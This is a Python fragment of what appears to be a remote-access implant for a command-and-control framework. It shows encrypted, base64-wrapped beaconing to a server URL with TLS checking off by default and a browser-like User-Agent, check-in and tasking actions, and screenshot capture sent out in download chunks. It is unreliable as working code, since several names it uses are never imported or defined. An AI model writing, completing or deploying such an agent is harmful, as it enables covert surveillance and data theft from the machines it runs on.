import ssl, os, json, base64, urllib.request
from Crypto.Cipher import AES
class Transport(object):
    def __init__(self, url, uuid_str, key, verify_tls=False):
        self.url = url
        self.uuid = uuid_str
        self.key = key or b""
        self.verify_tls = verify_tls
        self._ctx = None

    # -- URL helpers -----------------------------------------------------
    def _ssl_ctx(self):
        if self._ctx is None:
            ctx = ssl.create_default_context()
            if not self.verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            self._ctx = ctx
        return self._ctx

    def _enc(self, plaintext):
        if not self.key:
            return plaintext
        from Crypto.Cipher import AES
        iv = os.urandom(16)
        ct = AES.new(self.key, AES.MODE_CBC, iv).encrypt(_pkcs7_pad(plaintext))
        blob = iv + ct
        return blob + hmac.new(self.key, blob, hashlib.sha256).digest()

    def _dec(self, message):
        if not self.key:
            return message
        from Crypto.Cipher import AES
        if len(message) < 48:
            raise ValueError("message too short for aes256_hmac")
        mac, blob = message[-32:], message[:-32]
        want = hmac.new(self.key, blob, hashlib.sha256).digest()
        if not hmac.compare_digest(mac, want):
            raise ValueError("hmac validation failed")
        iv, ct = blob[:16], blob[16:]
        return _pkcs7_unpad(AES.new(self.key, AES.MODE_CBC, iv).decrypt(ct))

    # -- request ---------------------------------------------------------
    def post(self, message, timeout=45):
        body = base64.b64encode(
            self.uuid.encode() + self._enc(json.dumps(message, separators=(",", ":")).encode())
        )
        req = urllib.request.Request(
            self.url, data=body, method="POST",
            headers={
                "Content-Type": "application/octet-stream",
                "User-Agent": CFG.get("user_agent") or "Mozilla/5.0",
                "Accept": "*/*",
            },
        )
        try:
            if self.url.lower().startswith("https"):
                resp = urllib.request.urlopen(req, timeout=timeout, context=self._ssl_ctx())
            else:
                resp = urllib.request.urlopen(req, timeout=timeout)
            raw = resp.read()
        except urllib.error.HTTPError as exc:
            log("HTTP %s url=%s body=%r" % (exc.code, self.url, (exc.read() or b"")[:200]))
            return {}
        except Exception as exc:
            log("post failed url=%s err=%s" % (self.url, exc))
            return {}
        if not raw:
            return {}
        try:
            data = base64.b64decode(raw)
        except Exception:
            log("reply is not base64: %r" % raw[:120])
            return {}
        if len(data) > 36:
            data = data[36:]
        try:
            return json.loads(self._dec(data).decode("utf-8", "replace"))
        except Exception as exc:
            log("reply decode failed: %s raw=%r" % (exc, data[:64]))
            return {}

class Agent:
    def messages(self):
        return [{"action": "checkin"}, {"action": "get_tasking"},
                {"action": "post_response"}]
    def capture(self):
        result = self.route("screen.shot", {})
        self.transfer(result, is_screenshot=True)

    def chunks(self, piece):
        return {"download": {"chunk_data": base64.b64encode(piece).decode()}}
